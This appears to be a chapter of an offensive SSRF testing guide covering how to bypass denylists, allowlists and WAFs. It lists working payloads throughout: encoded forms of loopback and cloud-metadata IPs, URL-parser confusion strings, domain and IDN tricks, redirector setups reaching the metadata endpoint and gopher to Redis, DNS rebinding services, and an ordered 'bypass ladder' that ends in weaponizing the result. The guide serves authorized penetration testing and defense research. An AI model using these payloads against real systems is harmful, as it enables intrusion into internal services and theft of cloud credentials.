# Filter, Allowlist & WAF Bypass

SSRF defenses fall into two families, and they fail for different reasons:

- **Denylist** ("block `127.*`, `localhost`, `169.254.*`, RFC1918") → beaten by
  *representing the same address differently* (§IP-encoding) or *resolving to it later*
  (§redirect/§rebinding).
- **Allowlist** ("only `*.allowed.com`") → beaten by *parser disagreement* (the validated
  string's host ≠ the connected host, §URL-parser confusion) or by *making an allowed name
  point internal* (§rebinding, §suffix tricks).

The root cause of almost every bypass: **the URL is parsed/validated by one component and
fetched by another, and they disagree** — or the IP is checked *before* resolution and
connected *after*. PortSwigger's
[URL Validation Bypass Cheat Sheet](https://portswigger.net/research/introducing-the-url-validation-bypass-cheat-sheet)
is the canonical generator; ⚑ the correct defense is "resolve, then validate the resolved
IP at connection time, pin it, and disable redirects" — until you see that, assume a
bypass exists.

---

## Step 0 — fingerprint the parser before spraying

Don't brute-force encodings blindly; learn which stack you're fighting:
- **Error strings** reveal the client/language (`requests`, `curl error 7`, `java.net`,
  `ENOTFOUND`/`EAI_AGAIN`, `dial tcp`).
- **What your OOB host receives** — the `User-Agent` and whether a `PUT`/custom header
  survived — tells you the client and its capabilities.
- **A/B single changes:** does `127.1` resolve? does `0177.0.0.1`? does `http://a@b`
  connect to `a` or `b`? Each answer narrows the parser.

Known library behaviors (from the [OWASP SSRF Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Server_Side_Request_Forgery_Prevention_Cheat_Sheet.html)):
`.NET IPAddress.TryParse` accepts many hex/octal/dword forms; Python/`inet_aton`-based
resolution honors octal/decimal/dword; the JS `ip-address` lib historically read leading-
zero octets as **decimal** while the WHATWG URL parser and `getaddrinfo` read them as
**octal** (CVE-2026-69192) — a perfect validator-vs-resolver split.

---

## §1 — IP-address representations (defeat denylists)

Same destination, different string. Full list in `03` §A; the arsenal:

- **Decimal/DWORD:** `2130706433` (127.0.0.1), `2852039166` (169.254.169.254).
- **DWORD overflow:** add 2^32·k → `45080379393` still resolves to 127.0.0.1.
- **Octal (leading zero):** `0177.0.0.1`, zero-padded `0177.0000.0000.0001`.
- **Hex:** packed `0x7f000001`, dotted `0x7f.0x0.0x0.0x1`, `0xA9FEA9FE`.
- **Mixed base:** `0x7f.0.0.1`, `0177.0.0.0x1`.
- **Abbreviated:** `127.1`, `127.0.1`, bare `0`.
- **IPv6:** `[::1]`, `[::]`, `[::ffff:127.0.0.1]`, `[::ffff:7f00:1]`,
  `[0:0:0:0:0:ffff:169.254.169.254]`.
- **`0.0.0.0`:** reaches loopback-bound services on Linux/macOS (the
  [0.0.0.0-day](https://oligo.security/blog/0-0-0-0-day-exploiting-localhost-apis-from-the-browser)).
- **Unicode/enclosed digits:** `①②⑦.⓪.⓪.①`, Thai `๑๒๗`, ideographic dots `169。254。169。254`.

⚑ Combine with path/scheme so the *whole* URL is valid: `http://0x7f000001:80/admin`.

## §2 — URL-parser confusion (defeat allowlists)

Make the validator see `allowed.com` and the client connect elsewhere. Which trick works
depends on §0. Try in this order (most reliable first):

- **`@` userinfo:** `http://allowed.com@169.254.169.254/` — ★ everything before `@` is
  credentials to the client.
- **Fragment `#`:** `http://169.254.169.254#@allowed.com/`,
  `http://169.254.169.254#.allowed.com/`.
- **Backslash `\`:** `http://allowed.com\@169.254.169.254/`,
  `http://169.254.169.254\.allowed.com/`.
- **Double `@` / `&`:** `http://allowed.com@@169.254.169.254/`,
  `http://allowed.com&@169.254.169.254#@allowed.com`.
- **Missing/extra slashes:** `http:169.254.169.254/`, `http:/169.254.169.254/`,
  `http:////169.254.169.254/`, scheme-relative `//169.254.169.254/`.
- **Whitespace/control split:** `%09` (tab), `%0d%0a` (CRLF), `%20`, and ★ unicode line
  separators `U+2028`/`U+2029` to defeat a `^allowed$` regex:
  `evil.com%E2%80%A8allowed.com`.
- **Normalization to empty:** zero-width space, soft-hyphen (`%C2%AD`), word-joiner
  (`%E2%81%A0`) inside a blocked keyword (`169%C2%AD.254.169.254`, `metadata%C2%AD`).
- **Credential+port noise:** `http://127.1.1.1:80\@@127.2.2.2:80/`,
  `http://1.1.1.1 &@2.2.2.2# @3.3.3.3/`.
- **PHP `parse_url`/`filter_var`:** `0://169.254.169.254:80;http://allowed.com:80/`,
  `http://test???169.254.169.254/`.

## §3 — Allowlist domain tricks (no parser bug needed)

- **Suffix match abuse** (`endsWith('allowed.com')`): register/point
  `169.254.169.254.‹your-domain›` → A-record to `169.254.169.254`; or `allowed.com.‹your-
  domain›`. If *any* `*.allowed.com` resolves internally, use that directly.
- **Substring match abuse** (`contains('allowed.com')`):
  `http://allowed.com.‹your-domain›/`, `http://169.254.169.254/?x=allowed.com`.
- **Trailing dot / case:** `allowed.com.`, `ALLOWED.COM`, IDN `аllowed.com` (Cyrillic а).
- **Your own DNS → internal:** point a name *you* own at `127.0.0.1`/`169.254.169.254`/an
  internal IP (`nip.io`, `localtest.me`, `*.localhost`, `sslip.io`, or your zone). This is
  the cleanest allowlist-adjacent bypass when the allowlist is actually a *denylist of
  IPs* applied after resolving *your* name.

## §4 — Redirect to internal (defeat both, if redirects are followed)

★ The single most reliable bypass, because the validated URL is allowed and the *redirect
target* is never re-validated by many clients.
- **Open redirect on an allowed host:** feed `https://allowed.com/redirect?to=http://
  169.254.169.254/…`.
- **Self-hosted redirector:** your server replies `30x` with
  `Location: http://169.254.169.254/latest/meta-data/`.
- **Preserve method+body:** use **307/308** (not 301/302) to carry a `PUT`/`POST` across
  the hop — required for IMDSv2 token `PUT` and for gopher-ish bodies.
- **Protocol downgrade/switch:** redirect `https://` → `http://` → (if supported)
  `gopher://127.0.0.1:6379/_…`.
- Helpers: `https://307.r3dir.me/--to/?url=…`, `‹hash›.302.r3dir.me`.
- ⚑ Some clients cap/disable redirects or re-validate each hop. Test: point an allowed URL
  at your redirector to your OOB host — if the callback lands, redirects are followed.

## §5 — DNS rebinding & TOCTOU (defeat connection-time-but-cached checks)

When the app *does* resolve and validate the IP, attack the gap between validation and
connection.
- **Rebinding:** a host you control answers **public IP** (passes the check) then flips to
  **internal IP** on the next lookup (the actual fetch). Low TTL (0–1s). Services:
  `make-1.2.3.4-rebind-169.254-169.254-rr.1u.ms`, `rbndr`, or your own authoritative DNS.
- **Multi-record:** return both a public A and an internal A/AAAA; validator checks one,
  client connects to the other. ★ An **AAAA-only** host bypasses A-record-only checks.
- **TOCTOU race:** no rebinder needed — flip answers from your authoritative server, or
  fire many parallel requests so some land after the flip.
- ⚑ Defeated only by **resolve-once-then-connect-to-that-exact-IP** (pinning). If the app
  re-resolves for the fetch, rebinding works.

## §6 — Scheme / keyword WAF evasion

- **Block on `file`/`gopher`/`dict`:** case (`File://`, `GOPHER://`), add junk the parser
  trims, or reach the scheme via a redirect (`§4`) so the *initial* URL looks like plain
  `http`.
- **Block on `169.254` / `metadata` / `latest`:** numeric IP forms (`§1`), URL-encode
  (`%31%36%39`, `%6d%65%74%61-data`), double-encode (`%2561dmin`), or insert
  normalize-to-empty chars (`§2`).
- **Request-level WAF:** put the payload in a header/body field the WAF doesn't inspect,
  chunk/encode the body, or use a second-order sink (value stored now, fetched later by a
  worker that sits behind the WAF — `03` §H4).

## §7 — "Four bypasses" field notes (what actually keeps working)

From real engagements (e.g. [Four SSRF bypasses in four months](https://itnext.io/four-ssrf-bypasses-in-four-months-5545895efb15)):
1. The app blocks IPs but resolves hostnames → point **your** hostname at the internal IP.
2. The app blocks on the *first* DNS answer → return an internal **second** answer / AAAA.
3. The app validates then re-fetches → **rebind/TOCTOU**.
4. The app allowlists a host but follows redirects → **open redirect / self-redirect**.

---

## Bypass ladder (run in this order)

```
1. Canonical internal URL (baseline — maybe nothing's filtered)
2. IP encodings (§1)                       — cheap, beats most denylists
3. URL-parser confusion (§2)               — beats most allowlists
4. Domain/DNS tricks (§3)                  — your-name → internal
5. Redirect to internal (§4)               — beats string checks entirely  ★
6. DNS rebinding / TOCTOU (§5)             — beats connection-time-ish checks ★
7. Scheme/keyword WAF evasion (§6)         — layer on top of 2–6
8. Second-order / header / different sink  — change the battlefield
```

Each rung attacks a different assumption; climb until one lands, then weaponize per `06`
(schemes) / `04` (cloud) / `08` (impact).
